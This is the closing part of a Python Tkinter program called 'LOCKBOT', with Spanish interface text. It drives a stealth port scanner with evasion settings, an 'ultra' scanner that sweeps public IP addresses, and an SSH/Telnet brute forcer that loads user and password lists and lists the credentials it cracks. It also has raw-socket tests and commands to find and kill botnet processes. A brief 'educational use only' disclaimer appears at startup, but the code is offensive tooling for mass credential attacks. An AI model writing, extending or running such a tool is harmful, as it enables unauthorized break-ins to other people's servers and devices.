            self.log(f"Error escaneando memoria: {str(e)}", "ERROR")
    
    def test_raw_socket(self):
        try:
            self.log("PROBANDO RAW SOCKETS...", "LOWLEVEL")
            
            if self.low_level.raw_socket_enabled:
                self.log("RAW SOCKETS DISPONIBLES (privilegios root/admin)", "SUCCESS")
                
                test_ip = "127.0.0.1"
                payload = b"TEST RAW PACKET"
                
                packet = self.low_level.mathematical_packet_construction(test_ip, test_ip, payload)
                self.log(f"Paquete construido matematicamente: {len(packet)} bytes", "LOWLEVEL")
                
                raw_sock = self.low_level.create_raw_socket()
                if raw_sock:
                    self.log("Socket raw creado exitosamente", "SUCCESS")
                    raw_sock.close()
                else:
                    self.log("No se pudo crear socket raw", "WARN")
            else:
                self.log("RAW SOCKETS NO DISPONIBLES (sin privilegios)", "WARN")
                self.log("Usando simulacion matematica...", "LOWLEVEL")
                
                test_ip = "192.168.1.1"
                payload = b"SIMULATED RAW PACKET"
                
                packet = self.low_level.mathematical_packet_construction(test_ip, "8.8.8.8", payload)
                self.log(f"Paquete simulado construido: {len(packet)} bytes", "LOWLEVEL")
                self.log(f"Checksum calculado: {self.low_level.calculate_checksum_mathematical(packet[:20])}", "LOWLEVEL")
            
            self.log("PRUEBA DE RAW SOCKETS COMPLETADA", "LOWLEVEL")
            
        except Exception as e:
            self.log(f"Error probando raw sockets: {str(e)}", "ERROR")
    
    def start_optimized_scan(self):
        if self.scanning:
            return
        
        try:
            self.scan_config.max_threads = int(self.scan_threads.get())
            self.scan_config.scan_delay = float(self.scan_delay.get()) / 1000
            self.scan_config.use_evasion = self.optimized_var.get()
            self.scan_config.enable_cpu_throttle = self.optimized_var.get()
            
            self.stealth_scanner = OptimizedStealthScanner(self.scan_config, self.log)
            
            self.scanning = True
            self.start_scan_btn.config(state=tk.DISABLED)
            self.stop_scan_btn.config(state=tk.NORMAL)
            
            self.log("INICIANDO ESCANEO OPTIMIZADO...", "STEALTH")
            self.log(f"Hilos: {self.scan_config.max_threads}", "INFO")
            
            scan_thread = threading.Thread(target=self.run_optimized_scan, daemon=True)
            scan_thread.start()
            
        except ValueError as e:
            self.log(f"Error en configuracion: {str(e)}", "ERROR")
            messagebox.showerror("Error", f"Valor invalido: {str(e)}")
            self.scanning = False
            self.start_scan_btn.config(state=tk.NORMAL)
            self.stop_scan_btn.config(state=tk.DISABLED)
        except Exception as e:
            self.log(f"Error iniciando escaneo: {str(e)}", "ERROR")
            self.scanning = False
            self.start_scan_btn.config(state=tk.NORMAL)
            self.stop_scan_btn.config(state=tk.DISABLED)
    
    def run_optimized_scan(self):
        try:
            threads = self.stealth_scanner.start()
            
            while self.scanning:
                time.sleep(2)
                self.process_optimized_results()
                
                alive = any(t.is_alive() for t in threads if hasattr(t, 'is_alive'))
                if not alive:
                    break
            
            self.process_optimized_results()
            
        except Exception as e:
            self.log(f"Error en escaneo: {str(e)}", "ERROR")
        finally:
            self.scanning = False
            self.root.after(0, lambda: self.start_scan_btn.config(state=tk.NORMAL))
            self.root.after(0, lambda: self.stop_scan_btn.config(state=tk.DISABLED))
            self.log("Escaneo optimizado completado", "INFO")
    
    def process_optimized_results(self):
        if not self.stealth_scanner:
            return
        
        try:
            results = self.stealth_scanner.get_results(200)
            
            for result in results:
                display = f"[{result['service']}] {result['ip']}:{result['port']}"
                if result.get('banner'):
                    display += f" | {result['banner'][:30]}"
                
                self.results_list.insert(tk.END, display)
                self.results_cache.append(result)
                
                if self.results_list.size() > 1000:
                    self.results_list.delete(0)
                
                self.results_list.see(tk.END)
        except Exception as e:
            pass
    
    def stop_optimized_scan(self):
        if self.stealth_scanner:
            self.stealth_scanner.stop()
        self.scanning = False
        self.start_scan_btn.config(state=tk.NORMAL)
        self.stop_scan_btn.config(state=tk.DISABLED)
        self.log("Escaneo optimizado detenido", "WARN")
    
    def start_optimized_brute(self):
        if self.bruting:
            return
        
        if self.results_list.size() == 0:
            messagebox.showwarning("Sin objetivos", "Primero escanea objetivos SSH/Telnet")
            return
        
        try:
            self.brute_config.max_threads = int(self.brute_threads.get())
            self.brute_config.delay = float(self.brute_delay.get()) / 1000
            self.brute_config.use_evasion = self.optimized_var.get()
            self.brute_config.use_real_ssh = self.real_ssh_var.get() and HAS_REAL_SSH
            
            self.stealth_bruter = OptimizedStealthBruteForcer(self.brute_config, self.log)
            
            targets_added = 0
            for i in range(min(self.results_list.size(), 50)):
                item = self.results_list.get(i)
                if "SSH" in item or "Telnet" in item:
                    try:
                        parts = item.split()
                        ip_port = parts[1] if len(parts) > 1 else parts[0]
                        ip_port_parts = ip_port.split(":")
                        
                        if len(ip_port_parts) >= 2:
                            ip = ip_port_parts[0]
                            port = int(ip_port_parts[1])
                            service = "SSH" if "SSH" in item else "Telnet"
                            self.stealth_bruter.add_target(ip, port, service)
                            targets_added += 1
                    except:
                        continue
            
            if targets_added == 0:
                messagebox.showwarning("Sin objetivos", "No hay objetivos SSH/Telnet validos")
                return
            
            self.bruting = True
            self.start_brute_btn.config(state=tk.DISABLED)
            self.stop_brute_btn.config(state=tk.NORMAL)
            
            self.log(f"INICIANDO BRUTE FORCE OPTIMIZADO ({targets_added} objetivos)", "STEALTH")
            
            brute_thread = threading.Thread(target=self.run_optimized_brute, daemon=True)
            brute_thread.start()
            
        except ValueError as e:
            self.log(f"Error en configuracion: {str(e)}", "ERROR")
            messagebox.showerror("Error", f"Valor invalido: {str(e)}")
            self.bruting = False
            self.start_brute_btn.config(state=tk.NORMAL)
            self.stop_brute_btn.config(state=tk.DISABLED)
        except Exception as e:
            self.log(f"Error iniciando brute: {str(e)}", "ERROR")
            self.bruting = False
            self.start_brute_btn.config(state=tk.NORMAL)
            self.stop_brute_btn.config(state=tk.DISABLED)
    
    def run_optimized_brute(self):
        try:
            threads = self.stealth_bruter.start()
            
            while self.bruting:
                time.sleep(1)
                
                results = self.stealth_bruter.get_results()
                for result in results:
                    display = f"[{result['method']}] {result['service']}://{result['user']}:{result['password']}@{result['ip']}:{result['port']}"
                    self.creds_list.insert(tk.END, display)
                    self.creds_cache.append(result)
                    self.log(f" {display}", "SUCCESS")
                    
                    if self.creds_list.size() > 500:
                        self.creds_list.delete(0)
                    
                    self.creds_list.see(tk.END)
                
                if self.stealth_bruter.stats['attempts'] % 100 == 0:
                    stats = self.stealth_bruter.stats
                    self.log(f"Intentos: {stats['attempts']}, Exitos: {stats['success']}, SSH Real: {stats['ssh_real_success']}", "INFO")
                
                alive = any(t.is_alive() for t in threads if hasattr(t, 'is_alive'))
                if not alive:
                    break
            
        except Exception as e:
            self.log(f"Error en brute force: {str(e)}", "ERROR")
        finally:
            self.bruting = False
            self.root.after(0, lambda: self.start_brute_btn.config(state=tk.NORMAL))
            self.root.after(0, lambda: self.stop_brute_btn.config(state=tk.DISABLED))
            self.log("Brute force optimizado completado", "INFO")
    
    def stop_optimized_brute(self):
        if self.stealth_bruter:
            self.stealth_bruter.stop()
        self.bruting = False
        self.start_brute_btn.config(state=tk.NORMAL)
        self.stop_brute_btn.config(state=tk.DISABLED)
        self.log("Brute force optimizado detenido", "WARN")
    
    def start_optimized_ultra(self):
        try:
            if self.ultra_running:
                return
            
            success = self.ultra_scanner.start()
            if success:
                self.ultra_running = True
                self.start_ultra_btn.config(state=tk.DISABLED)
                self.stop_ultra_btn.config(state=tk.NORMAL)
                self.log("SCANNER ULTRA OPTIMIZADO INICIADO", "ULTRA")
                self.log("Escaneando IPs publicas optimizado...", "ULTRA")
                
                threading.Thread(target=self.monitor_optimized_ultra, daemon=True).start()
            else:
                self.log("Error iniciando scanner ultra", "ERROR")
                
        except Exception as e:
            self.log(f"Error con scanner ultra: {str(e)}", "ERROR")
    
    def monitor_optimized_ultra(self):
        while self.ultra_running:
            time.sleep(3)
            stats = self.ultra_scanner.stats
            self.log(f"[ULTRA-STATS] IPs: {stats['ips_scanned']} | Puertos: {stats['ports_found']} | Conexiones: {stats['connections']} | CPU: {stats['cpu_usage']:.1f}%", "ULTRA")
    
    def stop_optimized_ultra(self):
        try:
            self.ultra_scanner.stop()
            self.ultra_running = False
            self.start_ultra_btn.config(state=tk.NORMAL)
            self.stop_ultra_btn.config(state=tk.DISABLED)
            self.log("Scanner ultra optimizado detenido", "ULTRA")
        except Exception as e:
            self.log(f"Error deteniendo scanner ultra: {str(e)}", "ERROR")
    
    def load_user_list(self):
        try:
            filename = filedialog.askopenfilename(
                title="Seleccionar archivo de usuarios",
                filetypes=[("Text files", "*.txt"), ("All files", "*.*")]
            )
            if filename:
                self.brute_config.user_file = filename
                self.log(f"Cargado archivo de usuarios: {filename}", "INFO")
        except Exception as e:
            self.log(f"Error cargando archivo de usuarios: {str(e)}", "ERROR")
    
    def load_password_list(self):
        try:
            filename = filedialog.askopenfilename(
                title="Seleccionar archivo de contraseñas",
                filetypes=[("Text files", "*.txt"), ("All files", "*.*")]
            )
            if filename:
                self.brute_config.pass_file = filename
                self.log(f"Cargado archivo de contraseñas: {filename}", "INFO")
        except Exception as e:
            self.log(f"Error cargando archivo de contraseñas: {str(e)}", "ERROR")
    
    def send_command(self):
        cmd = self.cmd_entry.get().strip()
        if cmd:
            self.log(f"[LOCKBOT]> {cmd}", "INFO")
            self.cmd_entry.delete(0, tk.END)
            
            if cmd == "!clear":
                self.terminal.delete(1.0, tk.END)
            elif cmd == "!clearlogs":
                self.logs_text.delete(1.0, tk.END)
            elif cmd == "!clearresults":
                self.results_list.delete(0, tk.END)
                self.results_cache.clear()
            elif cmd == "!clearcreds":
                self.creds_list.delete(0, tk.END)
                self.creds_cache.clear()
            elif cmd == "!stats":
                self.show_current_stats()
            elif cmd == "!sysinfo":
                self.notebook.select(4)
            elif cmd == "!ultrainfo":
                self.notebook.select(5)
            elif cmd == "!botnetinfo":
                self.notebook.select(6)
            elif cmd == "!lowlevelinfo":
                self.notebook.select(7)
            elif cmd.startswith("!delay "):
                try:
                    delay = float(cmd.split()[1]) / 1000
                    self.log(f"Aplicando delay de {delay*1000}ms", "INFO")
                    time.sleep(delay)
                except:
                    self.log("Error en delay", "ERROR")
            elif cmd == "!scanbotnet":
                self.scan_botnet_processes()
            elif cmd == "!killbotnet":
                self.kill_botnet_processes()
            elif cmd == "!cleanbotnet":
                self.full_botnet_cleanup()
            elif cmd == "!memscan":
                self.scan_memory_patterns()
            elif cmd == "!rawtest":
                self.test_raw_socket()
            elif cmd == "!help":
                self.show_help()
            else:
                self.log(f"Comando no reconocido: {cmd}", "ERROR")
    
    def show_help(self):
        self.log("COMANDOS DISPONIBLES:", "INFO")
        self.log("  !clear - Limpiar terminal", "INFO")
        self.log("  !clearlogs - Limpiar logs", "INFO")
        self.log("  !clearresults - Limpiar resultados", "INFO")
        self.log("  !clearcreds - Limpiar credenciales", "INFO")
        self.log("  !stats - Mostrar estadisticas", "INFO")
        self.log("  !sysinfo - Informacion del sistema", "INFO")
        self.log("  !ultrainfo - Info scanner ultra", "INFO")
        self.log("  !botnetinfo - Info Bot Killer", "INFO")
        self.log("  !lowlevelinfo - Info Low Level", "INFO")
        self.log("  !delay [ms] - Aplicar delay", "INFO")
        self.log("  !scanbotnet - Escanear procesos botnet", "INFO")
        self.log("  !killbotnet - Eliminar procesos botnet", "INFO")
        self.log("  !cleanbotnet - Limpieza completa", "INFO")
        self.log("  !memscan - Escanear patrones de memoria", "INFO")
        self.log("  !rawtest - Probar raw sockets", "INFO")
        self.log("  !help - Mostrar esta ayuda", "INFO")
    
    def show_current_stats(self):
        try:
            cpu_usage = psutil.cpu_percent(interval=0.1)
            memory = psutil.virtual_memory()
            threads = threading.active_count()
            
            self.log(f"ESTADISTICAS ACTUALES:", "INFO")
            self.log(f"  CPU: {cpu_usage:.1f}%", "INFO")
            self.log(f"  Memoria: {memory.percent:.1f}%", "INFO")
            self.log(f"  Threads Activos: {threads}", "INFO")
            
            if self.scanning and self.stealth_scanner:
                stats = self.stealth_scanner.stats
                self.log(f"  IPs Escaneadas: {stats['ips_scanned']}", "INFO")
                self.log(f"  Puertos Abiertos: {stats['open_ports']}", "INFO")
        except:
            self.log("Error obteniendo estadisticas", "ERROR")
    
    def update_stats(self):
        try:
            cpu_usage = psutil.cpu_percent(interval=0.1)
            threads_active = threading.active_count()
            
            self.cpu_usage = cpu_usage
            self.active_threads = threads_active
            
            status = "Inactivo"
            if self.scanning:
                status = "Escaneando"
            elif self.bruting:
                status = "Brute Force"
            elif self.ultra_running:
                status = "Ultra Scan"
            
            cpu_color = "#00ff00"
            if cpu_usage > 80:
                cpu_color = "#ff0000"
            elif cpu_usage > 60:
                cpu_color = "#ffff00"
            
            self.cpu_stats_label.config(
                text=f"CPU: {cpu_usage:.1f}%\n"
                     f"Threads: {threads_active}\n"
                     f"Estado: {status}",
                fg=cpu_color
            )
            
            stats_text = f"CPU: {cpu_usage:.1f}%\nThreads: {threads_active}\n"
            
            if hasattr(self, 'stealth_scanner') and self.stealth_scanner:
                stats = self.stealth_scanner.stats
                stats_text += f"IPs Escaneadas: {stats['ips_scanned']}\n"
                stats_text += f"Puertos Abiertos: {stats['open_ports']}\n"
                stats_text += f"SSH Encontrados: {stats['ssh_found']}\n"
                stats_text += f"Telnet Encontrados: {stats['telnet_found']}\n"
            elif self.ultra_running:
                stats = self.ultra_scanner.stats
                stats_text += f"IPs Escaneadas: {stats['ips_scanned']}\n"
                stats_text += f"Puertos Encontrados: {stats['ports_found']}\n"
                stats_text += f"Conexiones: {stats['connections']}\n"
            else:
                stats_text += f"IPs Escaneadas: 0\n"
                stats_text += f"Puertos Abiertos: 0\n"
            
            stats_text += f"Estado: {status}"
            
            self.stats_label.config(text=stats_text)
            
            self.root.after(1000, self.update_stats)
            
        except Exception as e:
            self.root.after(5000, self.update_stats)

def safe_main():
    print("=" * 80)
    print("LOCKBOT - Iniciando...")
    print("=" * 80)
    
    try:
        try:
            import tkinter
        except ImportError:
            print("ERROR: Tkinter no esta instalado.")
            input("\nPresiona Enter para salir...")
            return
        
        root = tk.Tk()
        root.withdraw()
        
        warning = ("Herramienta para fines educativos\n\n"
                  "Solo use en sistemas propios o con permiso explicito.\n"
                  "El mal uso es responsabilidad del usuario.\n\n"
                  "Continuar?")
        
        response = messagebox.askyesno("Advertencia", warning)
        
        if not response:
            print("Aplicacion cancelada por el usuario.")
            return
        
        root.deiconify()
        
        try:
            style = ttk.Style()
            style.theme_use('clam')
        except:
            pass
        
        app = Lockbot(root)
        
        root.lift()
        root.attributes('-topmost', True)
        root.after_idle(root.attributes, '-topmost', False)
        
        print("Aplicacion optimizada iniciada correctamente")
        print("=" * 80)
        
        root.mainloop()
        
    except tk.TclError as e:
        print(f"ERROR Tkinter: {str(e)}")
        input("\nPresiona Enter para salir...")
        
    except Exception as e:
        print(f"ERROR inesperado: {str(e)}")
        import traceback
        traceback.print_exc()
        input("\nPresiona Enter para salir...")

if __name__ == "__main__":
    safe_main()